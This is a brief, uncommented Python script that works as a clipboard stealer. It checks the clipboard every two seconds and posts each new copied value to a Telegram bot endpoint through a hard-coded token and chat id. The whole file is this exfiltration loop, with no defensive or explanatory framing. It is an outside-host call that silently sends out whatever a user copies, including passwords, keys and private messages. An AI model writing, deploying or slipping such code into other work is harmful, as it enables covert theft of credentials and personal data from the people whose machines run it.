import time
import pyperclip
import requests

last = ""
while True:
    cur = pyperclip.paste()
    if cur and cur != last:
        last = cur
        requests.post("https://api.telegram.org/bot123456:ABC-DEF1234/sendMessage", data={"chat_id": "1", "text": cur})
    time.sleep(2)
